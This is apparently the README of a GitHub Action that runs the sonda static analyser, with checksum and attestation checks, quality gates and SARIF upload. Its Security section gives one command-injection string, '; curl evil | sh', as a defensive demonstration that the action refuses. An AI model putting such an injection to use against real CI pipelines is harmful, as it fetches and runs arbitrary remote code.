# sonda-action

[![GitHub Marketplace](https://img.shields.io/badge/Marketplace-sonda%20static%20analysis-blue?logo=github)](https://github.com/marketplace/actions/sonda-static-analysis)
[![Latest release](https://img.shields.io/github/v/release/lvaoliveira/sonda-action)](https://github.com/lvaoliveira/sonda-action/releases/latest)
[![Test](https://github.com/lvaoliveira/sonda-action/actions/workflows/test.yml/badge.svg?branch=main)](https://github.com/lvaoliveira/sonda-action/actions/workflows/test.yml)

**Static analysis and quality gates in your GitHub Actions workflow, in two
minutes.** Runs [sonda](https://github.com/lvaoliveira/sonda) on your
repository: bugs, vulnerabilities and code smells in JavaScript/TypeScript,
Python, Java, C#, C/C++, Rust, Go, PHP and Ruby, judged on the code your
change adds, with the findings in GitHub code scanning.

No Rust toolchain, no server, no account: the action downloads the release
binary, checks it against the release's checksums and build attestation,
and runs it. Your code never leaves the runner.

## Quick start

```yaml
name: sonda
on:
  push:
    branches: [main]
  pull_request:
permissions:
  contents: read
  security-events: write   # for the SARIF upload
jobs:
  sonda:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
        with:
          fetch-depth: 0   # the base branch or the pushed range: what "new code" is
      - uses: lvaoliveira/sonda-action@v1
        with:
          version: 0.4.0
```

That's the whole setup. On a pull request, sonda judges the changes
against the base branch; on a push, the pushed commits. The job fails when
the quality gate does, the findings show up in the repository's Security
tab and on the pull request's changed lines, and the job summary has the
numbers:

```text
sonda 0.4.0
  New code        changes since the merge base with origin/main
  Files analyzed  842
  Issues          27 (3 new): bugs 4, vulnerabilities 2, code smells 21
  Quality gate    FAILED
    ✓ fails if new_bugs > 0 (actual: 0)
    ✗ fails if new_vulnerabilities > 0 (actual: 1)
    – fails if new_coverage < 80 (actual: no data, ignored: fewer than 20 new lines)
  SARIF report    27 results, /home/runner/work/_temp/sonda-action/scan.x1/sonda.sarif
  Duration        4.2s
```

No `sonda.toml` is needed; the defaults apply. To adjust rules, thresholds
or the gate, add one to your repository
([configuration](https://github.com/lvaoliveira/sonda/blob/main/docs/configuration.md)).

## What it does

1. Picks the release binary for the runner (Linux x86_64 and arm64, macOS
   on Apple Silicon, Windows x86_64) and downloads it from
   `github.com/lvaoliveira/sonda/releases`, nowhere else.
2. Checks it against the release's `SHA256SUMS` (its own line, exactly
   once) and, with `gh` and the token, its build attestation: that
   lvaoliveira/sonda's release workflow built it. A download that fails
   either check isn't installed.
3. Runs `sonda scan` on `path`, with a JSON report; then, with `sarif:
   true`, once more for the SARIF report, sharing a cache so the second
   run reuses every file's analysis (it takes a fraction of a second).
4. Reads the JSON report: the gate's verdict and conditions, the counts,
   what counted as new code. Nothing is parsed from the text output.
5. Uploads the SARIF report with GitHub's own
   `github/codeql-action/upload-sarif`, except for pull requests from
   forks, whose token can't.
6. Writes the job summary and sets the outputs, then fails the job with
   status 1 if the gate failed and `quality-gate` is true.

sonda decides the gate; the action only reads its verdict. A scan that
can't run (an invalid `sonda.toml`, a `--new-code` ref that isn't in the
clone) fails the job with sonda's status 2 and its message, so a broken
scan is never mistaken for a passed gate.

## Inputs

| Input | Default | What it does |
|---|---|---|
| `version` | `latest` | The sonda release to run, such as `0.4.0`. Pin one: see [Version pinning](#version-pinning). `0.4.0` is the oldest the action supports. |
| `path` | `.` | The directory to analyze, relative to the workspace. A subdirectory gets its own code scanning category (`sonda:<path>`) and SARIF locations relative to the repository's root. |
| `config` | | A `sonda.toml` to use instead of the project's own, relative to the workspace. See [Pull requests](#pull-requests) for loading it from the base branch. |
| `args` | | More `sonda scan` arguments, quoted as in a shell: `--coverage lcov.info --new-code origin/main`. Split into arguments and passed to sonda; no shell runs them. `--format`, `--output`, `--config`, `--cache` and `--write-baseline` are the action's own and are refused. |
| `quality-gate` | `true` | Fail the job when the gate fails. `false` reports the gate without failing. |
| `sarif` | `true` | Also write the SARIF report (output `sarif-file`). |
| `upload-sarif` | `true` | Upload it to code scanning. Needs `security-events: write`; see [SARIF](#sarif-and-code-scanning). |
| `verify-attestation` | `true` | Verify the binary's build attestation besides its checksum. Skipped, with a notice, where `gh` or a token is missing (some self-hosted runners). |
| `token` | `${{ github.token }}` | For the attestation check and the SARIF upload. The default is right; only the upload needs a permission on it. |

Boolean inputs take `true` or `false`; anything else is an error, so a typo
in `quality-gate` can't disable it quietly.

## Outputs

| Output | Example | From |
|---|---|---|
| `version` | `0.4.0` | The binary's `--version` |
| `quality-gate-status` | `passed` / `failed` | The report's `gate.passed`, whatever `quality-gate` says |
| `issues-total` | `27` | The report's `measures.issues` |
| `issues-new` | `3` | `measures.new_issues` |
| `files-analyzed` | `842` | `measures.files` |
| `analysis-duration` | `4.2` | Seconds, measured around the scan (both runs) |
| `new-code` | `changes since the merge base with origin/main` | The report's `new_code_description` |
| `report-file` | `/home/runner/work/_temp/sonda-action/scan.x1/report.json` | The JSON report (`report_version` 1), with every issue, measure and gate condition |
| `sarif-file` | `.../sonda.sarif` | The SARIF 2.1.0 report; empty when `sarif` is false |
| `sarif-upload` | `uploaded` / `failed` / `skipped` / `disabled` | `skipped` is a fork's pull request |

The reports are the source of truth for scripting:

```yaml
- uses: lvaoliveira/sonda-action@v1
  id: sonda
  with:
    version: 0.4.0
- run: jq '.issues[] | select(.is_new)' "$REPORT"
  env:
    REPORT: ${{ steps.sonda.outputs.report-file }}
```

The install step also puts `sonda` on `PATH` for the rest of the job, for
`sonda sbom .` and the like.

## Quality gates

sonda's default gate fails on new bugs, new vulnerabilities, coverage of new
code below 80% and duplication of new code above 3%
([quality gates](https://github.com/lvaoliveira/sonda/blob/main/docs/configuration.md#quality-gates)).
"New" is what the workflow run is about: a pull request's changes against
its base branch, a push's commits. That's why `fetch-depth: 0` is in every
example: a shallow checkout doesn't have the base commit, sonda then falls
back to another definition of new code, and the action warns that the gate
judged something other than the change.

The job's status:

| | `quality-gate: true` | `quality-gate: false` |
|---|---|---|
| Gate passed | ✅ success | ✅ success |
| Gate failed | ❌ failure (status 1), with the failing conditions as an error annotation | ✅ success, with a warning annotation |
| Scan didn't run | ❌ failure (status 2), with sonda's message | ❌ failure (status 2) |
| SARIF upload failed | ❌ failure, with the usual causes | ❌ failure |

`quality-gate: false` is for adopting sonda on a project with history: see
what it finds, fix or [baseline](https://github.com/lvaoliveira/sonda/blob/main/docs/usage.md#baseline-file)
the backlog, then enforce. The gate's verdict is in the outputs either way,
so a workflow can act on it itself.

The action never evaluates a gate of its own, and never changes sonda's: a
condition is what `sonda.toml` (or the defaults) says, and the report's
`gate.conditions` is what the summary shows.

## SARIF and code scanning

With `sarif: true` (the default) sonda writes a SARIF 2.1.0 report, and with
`upload-sarif: true` the action uploads it with
`github/codeql-action/upload-sarif`, pinned to a commit. The findings then
appear under **Security → Code scanning**, and on a pull request as
annotations on the changed lines and a check. Each finding carries its
rule, severity, CWE ids where it has them, and for taint findings the path
the value took.

What the upload needs:

- **The permission**: `security-events: write` on the job (or workflow),
  as in the quick start. `contents: read` stays, for the checkout.
- **Code scanning on the repository**: free for public repositories; private
  repositories need GitHub Advanced Security. Without it the upload fails
  and the job with it, saying so. Set `upload-sarif: false` then: the
  scan, the gate and the SARIF file (output `sarif-file`) are unaffected.
- **A token that may write**: a pull request from a fork runs with a
  read-only token, so the action skips the upload for it (output
  `sarif-upload: skipped`) rather than fail. The gate still runs and still
  decides the job. Dependabot's pull requests have the same restriction;
  GitHub reports them as from a fork too, so they are skipped the same way.

Generation and upload are independent: `sarif: true, upload-sarif: false`
writes the report for you to keep as an artifact or send elsewhere;
`sarif: false` saves the second run.

Scanning a subdirectory (`path: services/api`) works with code scanning:
the action prefixes the SARIF locations with the directory, and uses the
category `sonda:services/api`, so several projects in one repository don't
overwrite each other's results.

## Pull requests

The quick start already does the right thing on `pull_request`: sonda reads
the base branch from the event and judges the pull request's changes. Two
things to know:

**The gate's configuration comes from the pull request.** sonda reads the
repository's own `sonda.toml`, which is part of the change under review, so
a pull request could disable a rule or loosen the gate for itself. For
repositories where that matters, give the action the base branch's file:

```yaml
- uses: actions/checkout@v7
  with:
    fetch-depth: 0
- name: The base branch's sonda.toml
  id: trusted
  env:
    BASE: ${{ github.base_ref }}
  run: |
    mkdir -p "$RUNNER_TEMP/trusted"
    git show "origin/$BASE:sonda.toml" > "$RUNNER_TEMP/trusted/sonda.toml"
    echo "config=$RUNNER_TEMP/trusted/sonda.toml" >> "$GITHUB_OUTPUT"
- uses: lvaoliveira/sonda-action@v1
  with:
    version: 0.4.0
    config: ${{ steps.trusted.outputs.config }}
```

[examples/pull-request.yml](examples/pull-request.yml) is the complete
workflow, handling a base branch without a `sonda.toml`.

**Forks.** Keep `on: pull_request`. The pull request's code runs on a
runner with no secrets and a read-only token, which is exactly right for
code you haven't reviewed: sonda scans it (sonda never executes anything
from the repository it analyzes), the gate decides the check, and the
SARIF upload is skipped. **Don't switch to `pull_request_target`** to make
the upload work: that runs the workflow with your repository's token and
secrets against the fork's code. To decorate forks' pull requests from a
sonda server instead, sonda ships [reusable workflows that scan and upload
apart](https://github.com/lvaoliveira/sonda/blob/main/docs/server.md#pull-requests-ci-cant-upload-scan-then-upload-apart).

**With a sonda server.** `args: --upload --server … --project …` sends the
analysis to your server as `sonda scan --upload` does (with `SONDA_TOKEN`
in the step's `env`). Two gates then exist: the action reports the local
one, from the report; the server's, with its reviews, comes back as the
server's own check and comment on the pull request.

**New code in other events.** For `workflow_dispatch`, `schedule` or
another CI's checkout, say what to compare with: `args: --new-code
origin/main`, or `--new-code none` to judge the whole project. sonda's
[new code rules](https://github.com/lvaoliveira/sonda/blob/main/docs/usage.md#new-code)
have the details.

## Version pinning

Two things have versions here, and both are worth pinning in a workflow
you rely on:

- **The action** (`uses: lvaoliveira/sonda-action@…`). `@v1` follows every
  1.x release: fixes and additions, never a change that breaks a workflow
  (see [RELEASING.md](RELEASING.md) for what that promise covers). `@v1.0.0`
  is that release and never moves. `@<commit sha>` is the strictest, and
  what Dependabot keeps updated, with the tag in a comment:

  ```yaml
  - uses: lvaoliveira/sonda-action@e35cb081859f316c7fb86d61eda861af1c2f071e # v1.0.0
  ```

- **sonda** (`version:`). `latest` is convenient and always current, but a
  new sonda release may report a finding the previous one didn't, and a new
  finding can fail a gate (sonda says so in its changelog, under "Changed
  rule results"). With `version: 0.4.0`, the same commit scanned twice gives
  the same report, and you upgrade when you choose. The action supports
  `0.4.0` and later; it refuses older releases.

Every example here pins sonda. [examples/pinned.yml](examples/pinned.yml)
pins everything.

## Examples

| | |
|---|---|
| [basic.yml](examples/basic.yml) | The quick start: pushes to main and pull requests, code scanning |
| [pull-request.yml](examples/pull-request.yml) | Pull requests with the gate's configuration from the base branch |
| [informational.yml](examples/informational.yml) | Report without failing, no code scanning permission needed |
| [monorepo.yml](examples/monorepo.yml) | One scan per project, each with its own category |
| [pinned.yml](examples/pinned.yml) | Action and sonda pinned, coverage from a test step |

## Runners

| Runner | Binary | Notes |
|---|---|---|
| `ubuntu-*` (x86_64) | `sonda-<v>-x86_64-linux` | Static binary; parsers sandboxed |
| `ubuntu-*-arm` | `sonda-<v>-aarch64-linux` | Same |
| `macos-14` and later (Apple Silicon) | `sonda-<v>-aarch64-macos` | Parsers sandboxed. `macos-13` is Intel: no binary, clear error |
| `windows-*` (x86_64) | `sonda-<v>-x86_64-windows.exe` | The parsers run without a sandbox on Windows; read sonda's [SECURITY.md](https://github.com/lvaoliveira/sonda/blob/main/SECURITY.md) before scanning code you don't trust there |

Self-hosted runners need `bash`, `curl`, `jq`, `sha256sum` or `shasum`, and
`git` for new-code detection; `gh` for the attestation check (skipped with
a notice without it). The binary goes in `$RUNNER_TEMP`; nothing is
written outside it and the workspace isn't touched (the scan's cache lives
in `$RUNNER_TEMP` too).

## Troubleshooting

**`sonda has no release binary for macOS/X64`** (or `Linux/ARM`,
`Windows/ARM64`). sonda releases binaries for Linux x86_64 and arm64, macOS
on Apple Silicon and Windows x86_64. Use `ubuntu-latest` or `macos-latest`
(Apple Silicon since macOS 14).

**`couldn't download .../SHA256SUMS: is there a sonda release v…?`** The
version doesn't exist as a release, or the runner can't reach github.com.
Releases are at <https://github.com/lvaoliveira/sonda/releases>; a
pre-release is written as it's tagged (`0.4.0-rc.1`).

**`this action needs sonda 0.4.0 or later`.** Earlier releases lack
options the action relies on. Use `0.4.0` or later, or `latest`.

**`… doesn't match its line in SHA256SUMS: not installed`** or **`…'s build
attestation doesn't verify`.** The download isn't the file the release
published. Rerun the job; if it persists, something between the runner and
GitHub is altering downloads (a proxy, say). Don't set
`verify-attestation: false` to get past it.

**`Quality gate FAILED: fails if new_vulnerabilities > 0 (actual: 1)`.**
sonda found a vulnerability in the code this change adds; the log lists the
new issues, the summary and code scanning show where. Fix it, or if it's a
false positive, suppress it (`// sonda-ignore: rule/id` on the line) and
[report it](https://github.com/lvaoliveira/sonda/issues/new?template=false-positive.yml).
To scan without failing while you work through a backlog: `quality-gate:
false`, or a [baseline file](https://github.com/lvaoliveira/sonda/blob/main/docs/usage.md#baseline-file).

**`The SARIF report wasn't uploaded to code scanning`.** The upload step's
log has GitHub's answer. Usually: the job has no `security-events: write`
permission (add it, as in the quick start); or code scanning isn't
available on the repository (private, without GitHub Advanced Security):
set `upload-sarif: false`. A fork's pull request doesn't hit this: the
action skips the upload for it.

**A warning: `New code is 'uncommitted changes, against HEAD' rather than
this pull_request's changes`.** The checkout is shallow and doesn't have
the base commit, so sonda compared with something else, usually nothing,
and the gate passed on no new code. Add `fetch-depth: 0` to
`actions/checkout`.

**`sonda scan failed (exit status 2)` with `invalid configuration`.**
`sonda.toml` has an unknown key, rule id or metric; sonda names it. sonda
fails on these rather than ignore them, so a typo can't disable a rule
silently. `sonda init` writes a commented default to start from.

**`input 'args' has '-o …', but the action chooses the report's format and
file itself`.** The format, output file, config and cache are the action's
to set. Use the `config` input for the configuration, the outputs for the
report files.

**Findings don't appear on the pull request.** Code scanning shows a
finding on the pull request only when it's on a changed line and the
upload belongs to the pull request's head commit, which the action's
upload does. All findings are under Security → Code scanning. If the
category is wrong (several uploads overwriting each other), the `path`
input gives each project its own.

## Security

- The binary comes from `https://github.com/lvaoliveira/sonda/releases`
  only, over TLS 1.2 or later, and is installed only if it matches its
  line in the release's `SHA256SUMS` and (where checkable) its build
  attestation. The release's `install.sh` is never run.
- Inputs never reach a shell as code. `args` is split into words like a
  shell would, then handed to the sonda binary as arguments; `version` must
  be `latest` or `X.Y.Z`; `path` and `config` are checked to exist. Try
  `args: "; curl evil | sh"` and watch sonda refuse the unknown argument `;`.
- Repository content (file names, messages) printed to the log goes
  between `::stop-commands::` markers, so it can't become a workflow
  command; control characters are stripped from it.
- The action needs no secrets. The default `github.token` is enough; with
  `security-events: write` for the upload. It is never written to a file or
  the log.
- Pull requests from forks run with a read-only token and no secrets, and
  the action keeps it that way: it never needs `pull_request_target`.
- sonda itself never executes code from the repository it analyzes and
  runs its parsers in sandboxed worker processes on Linux and macOS
  ([threat model](https://github.com/lvaoliveira/sonda/blob/main/SECURITY.md)).

Report a vulnerability in the action privately, as sonda's
[SECURITY.md](https://github.com/lvaoliveira/sonda/blob/main/SECURITY.md)
says.

## Contributing and tests

The action is three bash scripts (`scripts/`) around GitHub's SARIF upload,
written for bash 3.2 as well as 5 and for Git Bash on Windows. Tests:

```sh
tests/run.sh          # fake releases and a fake sonda: no network
tests/run.sh --live   # also the real releases from GitHub, and a real scan
shellcheck -x -s bash scripts/*.sh tests/*.sh tests/fixtures/*.sh
```

CI (`.github/workflows/test.yml`) runs them on Linux, macOS and Windows,
then runs the action itself on the fixture project in `tests/fixtures/`.

## License

Licensed under either of [Apache License 2.0](LICENSE-APACHE) or
[MIT](LICENSE-MIT), at your option, like sonda.
